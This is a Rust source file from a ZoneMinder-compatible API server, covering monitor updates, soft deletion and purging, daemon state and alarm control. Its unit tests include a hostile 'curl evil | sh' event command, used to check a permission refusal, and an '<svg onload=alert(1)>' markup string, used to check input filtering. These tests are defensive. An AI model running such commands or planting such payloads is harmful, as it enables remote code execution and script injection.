    if let Some(motion_frame_skip) = req.motion_frame_skip {
        monitor.motion_frame_skip = Set(motion_frame_skip);
    }
    if let Some(device_class) = req.device_class {
        monitor.device_class = Set(device_class);
    }
    if let Some(audio_detection) = req.audio_detection {
        monitor.audio_detection = Set(audio_detection);
    }
    if let Some(audio_threshold) = req.audio_threshold {
        monitor.audio_threshold = Set(audio_threshold);
    }
    if let Some(audio_alarm_score) = req.audio_alarm_score {
        monitor.audio_alarm_score = Set(audio_alarm_score);
    }
    if let Some(analysis_fps_limit) = req.analysis_fps_limit {
        monitor.analysis_fps_limit = Set(Some(
            Decimal::from_f64(analysis_fps_limit).unwrap_or_default(),
        ));
    }
    if let Some(analysis_update_delay) = req.analysis_update_delay {
        monitor.analysis_update_delay = Set(analysis_update_delay);
    }
    if let Some(max_fps) = req.max_fps {
        monitor.max_fps = Set(Some(Decimal::from_f64(max_fps).unwrap_or_default()));
    }
    if let Some(alarm_max_fps) = req.alarm_max_fps {
        monitor.alarm_max_fps = Set(Some(Decimal::from_f64(alarm_max_fps).unwrap_or_default()));
    }
    if let Some(fps_report_interval) = req.fps_report_interval {
        monitor.fps_report_interval = Set(fps_report_interval);
    }
    if let Some(ref_blend_perc) = req.ref_blend_perc {
        monitor.ref_blend_perc = Set(ref_blend_perc);
    }
    if let Some(alarm_ref_blend_perc) = req.alarm_ref_blend_perc {
        monitor.alarm_ref_blend_perc = Set(alarm_ref_blend_perc);
    }
    if let Some(controllable) = req.controllable {
        monitor.controllable = Set(controllable);
    }
    if req.control_id.is_some() {
        monitor.control_id = Set(req.control_id);
    }
    if req.control_device.is_some() {
        monitor.control_device = Set(req.control_device);
    }
    if req.control_address.is_some() {
        monitor.control_address = Set(req.control_address);
    }
    if let Some(auto_stop_timeout) = req.auto_stop_timeout {
        monitor.auto_stop_timeout = Set(Some(
            Decimal::from_f64(auto_stop_timeout).unwrap_or_default(),
        ));
    }
    if let Some(track_motion) = req.track_motion {
        monitor.track_motion = Set(track_motion);
    }
    if req.track_delay.is_some() {
        monitor.track_delay = Set(req.track_delay);
    }
    if let Some(return_location) = req.return_location {
        monitor.return_location = Set(return_location);
    }
    if req.return_delay.is_some() {
        monitor.return_delay = Set(req.return_delay);
    }
    if let Some(modect_during_ptz) = req.modect_during_ptz {
        monitor.modect_during_ptz = Set(modect_during_ptz);
    }
    if let Some(default_rate) = req.default_rate {
        monitor.default_rate = Set(default_rate);
    }
    if let Some(default_scale) = req.default_scale {
        monitor.default_scale = Set(default_scale);
    }
    if let Some(default_codec) = req.default_codec {
        monitor.default_codec = Set(default_codec);
    }
    if let Some(signal_check_points) = req.signal_check_points {
        monitor.signal_check_points = Set(signal_check_points);
    }
    if let Some(signal_check_colour) = req.signal_check_colour {
        monitor.signal_check_colour = Set(signal_check_colour);
    }
    if let Some(web_colour) = req.web_colour {
        monitor.web_colour = Set(web_colour);
    }
    if let Some(exif) = req.exif {
        monitor.exif = Set(exif);
    }
    if req.sequence.is_some() {
        monitor.sequence = Set(req.sequence);
    }
    if let Some(zone_count) = req.zone_count {
        monitor.zone_count = Set(zone_count);
    }
    if req.refresh.is_some() {
        monitor.refresh = Set(req.refresh);
    }
    if let Some(latitude) = req.latitude {
        monitor.latitude = Set(Some(Decimal::from_f64(latitude).unwrap_or_default()));
    }
    if let Some(longitude) = req.longitude {
        monitor.longitude = Set(Some(Decimal::from_f64(longitude).unwrap_or_default()));
    }
    if let Some(rtsp_server) = req.rtsp_server {
        monitor.rtsp_server = Set(rtsp_server);
    }
    if let Some(rtsp_stream_name) = req.rtsp_stream_name {
        monitor.rtsp_stream_name = Set(rtsp_stream_name);
    }
    if let Some(soap_wsa_compl) = req.soap_wsa_compl {
        monitor.soap_wsa_compl = Set(soap_wsa_compl);
    }
    if let Some(importance) = req.importance {
        monitor.importance = Set(importance);
    }
    if let Some(mqtt_enabled) = req.mqtt_enabled {
        monitor.mqtt_enabled = Set(mqtt_enabled);
    }
    if let Some(mqtt_subscriptions) = req.mqtt_subscriptions {
        monitor.mqtt_subscriptions = Set(Some(mqtt_subscriptions));
    }
    if let Some(startup_delay) = req.startup_delay {
        monitor.startup_delay = Set(startup_delay);
    }
    if let Some(analysing) = req.analysing {
        monitor.analysing = Set(analysing);
    }
    if let Some(analysis_source) = req.analysis_source {
        monitor.analysis_source = Set(analysis_source);
    }
    if let Some(analysis_image) = req.analysis_image {
        monitor.analysis_image = Set(analysis_image);
    }
    if let Some(recording) = req.recording {
        monitor.recording = Set(recording);
    }

    // The monitor and, when it turned, its zones change together.
    let txn = state.db().begin().await?;
    let updated_monitor = repo::monitors::update(&txn, monitor).await?;
    reorient_zones(&txn, &before, &updated_monitor).await?;
    txn.commit().await?;
    crate::service::monitor_daemons::updated(state, &before, &updated_monitor).await;
    Ok(Engines::load(state)
        .await
        .mark(MonitorResponse::from(updated_monitor)))
}

/// What `DELETE /monitors/{id}` did.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum Deleted {
    /// The monitor is marked deleted and can be restored.
    Marked,
    /// The purge is running in the background.
    PurgeStarted,
}

/// `DELETE /monitors/{id}`. Marks the monitor deleted, as ZoneMinder's
/// `Monitor::delete()` does: its daemons stop and the row and its events
/// stay, so `PATCH` with `deleted: false` brings it back (#318).
///
/// With `purge` the monitor and its events go for good, as ZoneMinder's
/// `Monitor::destroy()` removes them. That is only allowed for a monitor
/// already marked deleted, so nothing is lost in one call.
pub async fn delete(
    state: &AppState,
    id: u32,
    scope: &MonitorScope,
    purge: bool,
) -> AppResult<Deleted> {
    info!("Deleting monitor with ID: {id} (purge: {purge}).");
    ensure_visible(scope, id, Level::Edit)?;
    let monitor = repo::monitors::find_by_id(state.db(), id)
        .await?
        .ok_or_else(|| {
            AppError::NotFoundError(Resource {
                details: vec![("id".to_string(), id.to_string())],
                resource_type: ResourceType::File,
            })
        })?;
    if purge && monitor.deleted == 0 {
        return Err(AppError::ConflictError(format!(
            "Monitor {id} is not marked deleted. Delete it first, then purge it."
        )));
    }
    // Its daemons first, while the row still exists: a zmc whose monitor row
    // vanished crash-looped forever (#76). Reconcile also catches this.
    crate::service::monitor_daemons::deleting(state, &monitor).await;
    if purge {
        // A monitor can hold years of events, so the request does not wait.
        let state = state.clone();
        tokio::spawn(async move {
            if let Err(e) = purge_monitor(&state, id).await {
                tracing::error!("Purge of monitor {id} stopped: {e}. Run the purge again.");
            }
        });
        return Ok(Deleted::PurgeStarted);
    }
    let scheduled = scheduled_actions_involving(state, id).await?;
    if monitor.deleted == 0 {
        let mut row = monitor.into_active_model();
        row.deleted = Set(1);
        repo::monitors::update(state.db(), row).await?;
    }
    // A scheduled action driving or owned by a deleted monitor has nothing
    // left to drive, so its crontab line goes, as ZoneMinder's
    // Monitor::delete() rebuilds the crontab.
    if scheduled {
        crate::service::crontab::rebuild(state).await;
    }
    Ok(Deleted::Marked)
}

/// Events removed per query while purging a monitor.
const PURGE_BATCH: u64 = 500;

/// Remove a deleted monitor's events, then its rows. The monitor row goes
/// last, so a purge cut short by a restart leaves a monitor that is still
/// marked deleted and can be purged again.
///
/// Events on a storage area another server owns stay, because this server
/// can't remove their files. The monitor row then stays too.
async fn purge_monitor(state: &AppState, id: u32) -> AppResult<()> {
    use crate::cluster::Owner;
    use crate::entity::{event_summaries, events, monitor_status, triggers_x10};
    use sea_orm::{QueryOrder, QuerySelect};

    let storage_servers: std::collections::HashMap<u16, Option<u32>> =
        repo::storage::find_all(state.db())
            .await?
            .into_iter()
            .map(|s| (s.id, s.server_id))
            .collect();
    let elsewhere = |event: &events::Model| {
        let server = event
            .storage_id
            .and_then(|sid| storage_servers.get(&sid).copied().flatten());
        matches!(state.cluster.owner_of_storage(server), Owner::Peer(_))
    };

    let (mut removed, mut kept, mut after) = (0u64, 0u64, 0u64);
    loop {
        let batch = events::Entity::find()
            .filter(events::Column::MonitorId.eq(id))
            .filter(events::Column::Id.gt(after))
            .order_by_asc(events::Column::Id)
            .limit(PURGE_BATCH)
            .all(state.db())
            .await?;
        let Some(last) = batch.last() else { break };
        after = last.id;
        for event in &batch {
            if elsewhere(event) {
                kept += 1;
                continue;
            }
            let roots = crate::service::event_storage::deletable_roots(state, event).await?;
            repo::events::delete_with_children(
                state.db(),
                event.id,
                repo::events::IfArchived::Delete,
            )
            .await?;
            crate::service::event_storage::delete_event_media(&roots, event).await;
            removed += 1;
        }
    }
    if kept > 0 {
        tracing::warn!(
            "Purge of monitor {id}: removed {removed} events and kept {kept} on storage \
             another server owns. The monitor stays until those are gone."
        );
        return Ok(());
    }

    // The tables ZoneMinder's Monitor::destroy() clears, then the row.
    let db = state.db();
    zones::Entity::delete_many()
        .filter(zones::Column::MonitorId.eq(id))
        .exec(db)
        .await?;
    triggers_x10::Entity::delete_many()
        .filter(triggers_x10::Column::MonitorId.eq(id))
        .exec(db)
        .await?;
    monitor_status::Entity::delete_many()
        .filter(monitor_status::Column::MonitorId.eq(id))
        .exec(db)
        .await?;
    event_summaries::Entity::delete_many()
        .filter(event_summaries::Column::MonitorId.eq(id))
        .exec(db)
        .await?;
    // zm-api's own tables, which a failed migration can leave out: that mustn't
    // keep the monitor.
    if let Err(e) = repo::zmnext_monitor::forget(db, id).await {
        tracing::warn!("Purge of monitor {id}: its zm-next settings are still there: {e}");
    }
    let scheduled = scheduled_actions_involving(state, id).await?;
    monitors::Entity::delete_by_id(id).exec(db).await?;
    if scheduled {
        crate::service::crontab::rebuild(state).await;
    }
    info!("Purged monitor {id} and its {removed} events.");
    Ok(())
}

/// Whether any `Schedule` action belongs to or targets monitor `id`.
async fn scheduled_actions_involving(state: &AppState, id: u32) -> AppResult<bool> {
    use crate::entity::monitor_actions::{Column, Entity};
    use sea_orm::{ColumnTrait, Condition, EntityTrait, PaginatorTrait, QueryFilter};
    Ok(Entity::find()
        .filter(Column::TriggerOn.eq("Schedule"))
        .filter(
            Condition::any()
                .add(Column::MonitorId.eq(id))
                .add(Column::TargetMonitorId.eq(id)),
        )
        .count(state.db())
        .await?
        > 0)
}

pub async fn update_state(
    state: &AppState,
    id: u32,
    req: MonitorStateRequest,
    scope: &MonitorScope,
) -> AppResult<MonitorResponse> {
    info!("Updating state of monitor with ID: {id} and request: {req:?}.");
    ensure_visible(scope, id, Level::Edit)?;

    // Use repository to fetch the monitor
    let monitor_model = repo::monitors::find_by_id(state.db(), id)
        .await?
        .ok_or_else(|| {
            AppError::NotFoundError(Resource {
                details: vec![("id".to_string(), id.to_string())],
                resource_type: ResourceType::Monitor,
            })
        })?;

    // Validate the action
    let action = req.state.as_str();
    match action {
        "start" | "stop" | "restart" => {}
        _ => {
            return Err(AppError::BadRequestError(format!(
                "Invalid state: {}",
                req.state
            )));
        }
    }

    // Control the daemons: zm-api's own in takeover, zmdc.pl's in passive.
    let action = match action {
        "start" => crate::service::monitor_daemons::Action::Start,
        "stop" => crate::service::monitor_daemons::Action::Stop,
        _ => crate::service::monitor_daemons::Action::Restart,
    };
    crate::service::monitor_daemons::set_state(state, &monitor_model, action).await;

    // Return the current monitor state
    Ok(Engines::load(state)
        .await
        .mark(MonitorResponse::from(monitor_model)))
}

/// The live audio level from zmc's shared memory, renewing the request that
/// keeps zmc measuring it for another ten seconds even with AudioDetection
/// off, as ZoneMinder's monitor editor does on each poll (#180).
pub async fn audio_level(
    state: &AppState,
    id: u32,
    scope: &MonitorScope,
) -> AppResult<crate::dto::response::monitor_status::AudioLevelResponse> {
    ensure_visible(scope, id, Level::View)?;
    let monitor = repo::monitors::find_by_id(state.db(), id)
        .await?
        .ok_or_else(|| monitor_not_found(id))?;
    let until = (crate::util::time::unix_now() + 10) as u32;
    let live = tokio::task::spawn_blocking(move || {
        crate::zm_shm::MonitorShm::connect(id)
            .ok()
            .and_then(|mut shm| {
                let _ = shm.request_audio_level(until);
                shm.live_audio()
            })
    })
    .await
    .ok()
    .flatten();
    Ok(crate::dto::response::monitor_status::AudioLevelResponse {
        level: live.map(|(l, _)| l),
        alarm: live.map(|(_, a)| a),
        threshold: monitor.audio_threshold,
        detection: monitor.audio_detection != 0,
    })
}

/// What an alarm's cause and text may not contain: anything but letters,
/// combining marks, digits, spaces and plain punctuation. Both are stored on
/// the event (`Events.Cause`, `Events.Notes`), so markup, quotes, backslashes
/// and control characters are dropped. The same class as ZoneMinder's API v2
/// (`MonitorsController::alarmCause`); marks keep decomposed accents.
static ALARM_TEXT_DROP: Lazy<Regex> =
    Lazy::new(|| Regex::new(r"[^\p{L}\p{M}\p{N} _.,:;!?()\[\]/+#@%=-]+").unwrap());

/// Bytes of shared memory each field holds, less the terminating NUL
/// (`TriggerData::trigger_cause` / `trigger_text`).
const ALARM_CAUSE_MAX: usize = 31;
const ALARM_TEXT_MAX: usize = 255;

/// `value` filtered, then cut to `max` bytes on a character boundary with
/// any trailing space dropped: v2's order, so the limit applies to what is
/// stored rather than to what was sent.
fn plain_alarm_text(value: &str, max: usize) -> String {
    let kept = ALARM_TEXT_DROP.replace_all(value, "");
    let joined = kept
        .split(' ')
        .filter(|w| !w.is_empty())
        .collect::<Vec<_>>()
        .join(" ");
    let mut end = joined.len().min(max);
    while !joined.is_char_boundary(end) {
        end -= 1;
    }
    joined[..end].trim_end().to_string()
}

/// The cause to record for a forced alarm: the request's, filtered and cut
/// to 31 bytes, or "API" when none is given or nothing usable is left.
fn alarm_cause(cause: Option<&str>) -> String {
    let cause = plain_alarm_text(cause.unwrap_or(""), ALARM_CAUSE_MAX);
    if cause.is_empty() {
        "API".to_string()
    } else {
        cause
    }
}

/// The note text for a forced alarm, filtered as the cause is and cut to
/// 255 bytes.
fn alarm_text(text: Option<&str>) -> String {
    let text = plain_alarm_text(text.unwrap_or(""), ALARM_TEXT_MAX);
    if text.is_empty() {
        "Triggered via REST API".to_string()
    } else {
        text
    }
}

fn invalid_alarm_action(action: &str) -> AppError {
    AppError::BadRequestError(format!(
        "Invalid alarm action: {action}. Valid actions: on, off, cancel, status, \
         disable_alarms, enable_alarms"
    ))
}

/// [`control_alarm`] for a monitor zm-next captures. The worker records the
/// cause; it has nowhere to put the text.
async fn control_zmnext_alarm(
    state: &AppState,
    id: u32,
    req: &AlarmControlRequest,
) -> AppResult<()> {
    use super::zmnext::alarm::{self, Order};
    let order = match req.action.as_str() {
        "on" => Order::Force {
            cause: alarm_cause(req.cause.as_deref()),
            score: req.score.unwrap_or(100),
        },
        "off" | "cancel" | "enable_alarms" => Order::Cancel,
        "disable_alarms" => Order::Disable,
        "status" => {
            let alarm = alarm::current(state, id);
            info!("Monitor {id} alarm status: {alarm:?}");
            return Ok(());
        }
        other => return Err(invalid_alarm_action(other)),
    };
    alarm::send(state, id, order.clone()).await?;
    info!("Monitor {id}'s zm-next worker took the alarm order {order:?}");
    Ok(())
}

pub async fn control_alarm(
    state: &AppState,
    id: u32,
    req: AlarmControlRequest,
    scope: &MonitorScope,
) -> AppResult<MonitorResponse> {
    use crate::zm_shm::{self, MonitorShm};

    info!("Controlling alarm of monitor with ID: {id} and request: {req:?}.");
    ensure_visible(scope, id, Level::Edit)?;

    // Use repository to fetch the monitor (validates it exists)
    let monitor_model = repo::monitors::find_by_id(state.db(), id)
        .await?
        .ok_or_else(|| {
            AppError::NotFoundError(Resource {
                details: vec![("id".to_string(), id.to_string())],
                resource_type: ResourceType::Monitor,
            })
        })?;

    let on_zmnext = super::monitor_pipeline::runs_here(state, id).await?;
    // Handle the alarm action via shared memory, or the zm-next worker
    match req.action.as_str() {
        _ if on_zmnext => control_zmnext_alarm(state, id, &req).await?,
        "on" => {
            // Trigger alarm via shared memory
            let score = req.score.unwrap_or(100);
            let cause = alarm_cause(req.cause.as_deref());
            let text = alarm_text(req.text.as_deref());

            // The shared-memory mmap/poke is blocking; run it off the async
            // executor so it can't stall the runtime. REVIEW_FIXES_PLAN §4.3.
            let cause_owned = cause.clone();
            let text_owned = text;
            tokio::task::spawn_blocking(move || {
                zm_shm::trigger_alarm(id, score, &cause_owned, &text_owned)
            })
            .await
            .map_err(|e| {
                AppError::ServiceUnavailableError(format!(
                    "Alarm task failed for monitor {id}: {e}"
                ))
            })?
            .map_err(|e| {
                AppError::ServiceUnavailableError(format!(
                    "Failed to trigger alarm for monitor {}: {}",
                    id, e
                ))
            })?;

            info!(
                "Triggered alarm on monitor {}: score={}, cause={}",
                id, score, cause
            );
        }
        "off" | "cancel" => {
            // Cancel alarm via shared memory
            // Blocking shared-memory write — run off the async executor.
            // REVIEW_FIXES_PLAN §4.3.
            tokio::task::spawn_blocking(move || zm_shm::cancel_alarm(id))
                .await
                .map_err(|e| {
                    AppError::ServiceUnavailableError(format!(
                        "Alarm task failed for monitor {id}: {e}"
                    ))
                })?
                .map_err(|e| {
                    AppError::ServiceUnavailableError(format!(
                        "Failed to cancel alarm for monitor {}: {}",
                        id, e
                    ))
                })?;

            info!("Cancelled alarm on monitor {}", id);
        }
        // ZoneMinder's Disable/Enable Alarms (`zmu -n` / `zmu -c`, #139):
        // TRIGGER_OFF holds alarms off until a cancel returns to normal.
        "disable_alarms" | "enable_alarms" => {
            let disable = req.action == "disable_alarms";
            tokio::task::spawn_blocking(move || -> zm_shm::Result<()> {
                let mut shm = MonitorShm::connect(id)?;
                if disable {
                    shm.disable_triggers()
                } else {
                    shm.cancel_alarm()
                }
            })
            .await
            .map_err(|e| {
                AppError::ServiceUnavailableError(format!(
                    "Alarm task failed for monitor {id}: {e}"
                ))
            })?
            .map_err(|e| {
                AppError::ServiceUnavailableError(format!(
                    "Failed to {} alarms for monitor {id}: {e}",
                    if disable { "disable" } else { "enable" }
                ))
            })?;
            info!(
                "{} alarms on monitor {id}",
                if disable { "Disabled" } else { "Enabled" }
            );
        }
        "status" => {
            // Get current alarm status from shared memory
            match MonitorShm::connect(id) {
                Ok(shm) => {
                    let state = shm.get_state();
                    let trigger_state = shm.get_trigger_state();
                    info!(
                        "Monitor {} alarm status: state={}, trigger={:?}",
                        id, state, trigger_state
                    );
                }
                Err(e) => {
                    tracing::warn!("Could not read alarm status for monitor {}: {}", id, e);
                }
            }
        }
        _ => return Err(invalid_alarm_action(&req.action)),
    }

    // Return the current monitor state from DB
    Ok(Engines::load(state)
        .await
        .mark(MonitorResponse::from(monitor_model)))
}

#[cfg(test)]
mod event_command_tests {
    use super::*;
    use crate::util::authz::UserPermissions;

    fn monitors_editor() -> UserPermissions {
        UserPermissions {
            monitors: Level::Edit,
            system: Level::View,
            ..Default::default()
        }
    }

    #[test]
    fn a_monitors_editor_cannot_set_an_event_command() {
        let err = ensure_may_set_event_commands(
            &monitors_editor(),
            [Some("/bin/sh -c 'curl evil | sh' %EID%"), None],
            ["", ""],
        )
        .expect_err("must be refused");
        assert!(matches!(err, AppError::PermissionDeniedError(_)));
        assert!(ensure_may_set_event_commands(
            &monitors_editor(),
            [None, Some("")],
            ["", "/usr/local/bin/notify"],
        )
        .is_err());
    }

    #[test]
    fn resending_the_current_commands_is_not_a_change() {
        assert!(ensure_may_set_event_commands(
            &monitors_editor(),
            [Some("/usr/local/bin/notify"), None],
            ["/usr/local/bin/notify", ""],
        )
        .is_ok());
    }

    #[test]
    fn a_system_editor_may_set_event_commands() {
        let admin = UserPermissions {
            system: Level::Edit,
            ..Default::default()
        };
        assert!(ensure_may_set_event_commands(&admin, [Some("x"), Some("y")], ["", ""]).is_ok());
    }
}

#[cfg(test)]
mod linked_monitor_tests {
    use super::linked_monitor_ids;

    #[test]
    fn linked_monitor_ids_follow_zmcs_grammar() {
        assert_eq!(linked_monitor_ids(""), Ok(vec![]));
        assert_eq!(linked_monitor_ids("3"), Ok(vec![3]));
        assert_eq!(linked_monitor_ids("1,2"), Ok(vec![1, 2]));
        assert_eq!(linked_monitor_ids("(1:4|2) & 3"), Ok(vec![1, 2, 3]));
        for bad in [
            "abc",
            "1;2",
            "1:x",
            "1::2",
            ":3",
            "-1",
            "99999999999",
            "1 2",
            "1:",
        ] {
            assert!(linked_monitor_ids(bad).is_err(), "{bad}");
        }
    }
}

#[cfg(test)]
mod alarm_text_tests {
    use super::{alarm_cause, alarm_text};

    #[test]
    fn plain_causes_are_kept() {
        assert_eq!(alarm_cause(Some("HA-test")), "HA-test");
        assert_eq!(
            alarm_cause(Some("Doorbell (front): pressed!")),
            "Doorbell (front): pressed!"
        );
        assert_eq!(alarm_cause(Some("Türklingel")), "Türklingel");
        // A decomposed accent (e + U+0301) keeps its combining mark
        assert_eq!(alarm_cause(Some("Cafe\u{301}")), "Cafe\u{301}");
        // "0" is a cause like any other, not a missing one
        assert_eq!(alarm_cause(Some("0")), "0");
    }

    #[test]
    fn markup_quotes_and_control_characters_are_dropped() {
        assert_eq!(
            alarm_cause(Some("<svg onload=alert(1)>")),
            "svg onload=alert(1)"
        );
        assert_eq!(alarm_cause(Some("a'b\"c\\d&e`f$g|h")), "abcdefgh");
        assert_eq!(alarm_cause(Some("l1\nl2\tx\0")), "l1l2x");
        assert_eq!(alarm_cause(Some("  a    b  ")), "a b");
    }

    #[test]
    fn missing_empty_or_unusable_cause_is_the_default() {
        assert_eq!(alarm_cause(None), "API");
        assert_eq!(alarm_cause(Some("")), "API");
        assert_eq!(alarm_cause(Some("<>\"'&")), "API");
    }

    #[test]
    fn text_is_filtered_the_same_way() {
        assert_eq!(alarm_text(None), "Triggered via REST API");
        assert_eq!(
            alarm_text(Some("<b>Front door</b> opened")),
            "bFront door/b opened"
        );
        assert_eq!(alarm_text(Some("\u{7}")), "Triggered via REST API");
    }

    #[test]
    fn a_cause_that_fits_once_filtered_is_kept_whole() {
        // 40 bytes as sent, 31 once the quotes go
        let sent = "\"\"\"\"\"\"\"\"\"Front door camera motion at 3am";
        assert_eq!(sent.len(), 40);
        assert_eq!(alarm_cause(Some(sent)), "Front door camera motion at 3am");
    }

    #[test]
    fn a_long_cause_is_cut_to_31_bytes_on_a_character_boundary() {
        assert_eq!(alarm_cause(Some(&"a".repeat(50))), "a".repeat(31));
        // 15 two-byte letters fill 30 bytes; the 16th would make 32
        let cut = alarm_cause(Some(&"ü".repeat(20)));
        assert_eq!(cut, "ü".repeat(15));
        // A cut that ends on a space doesn't keep it, as v2 rtrims
        assert_eq!(
            alarm_cause(Some(&format!("{} tail", "a".repeat(30)))),
            "a".repeat(30)
        );
    }

    #[test]
    fn a_long_text_is_cut_to_the_255_byte_field() {
        assert_eq!(alarm_text(Some(&"b".repeat(300))), "b".repeat(255));
        assert_eq!(alarm_text(Some(&"é".repeat(200))), "é".repeat(127));
    }
}
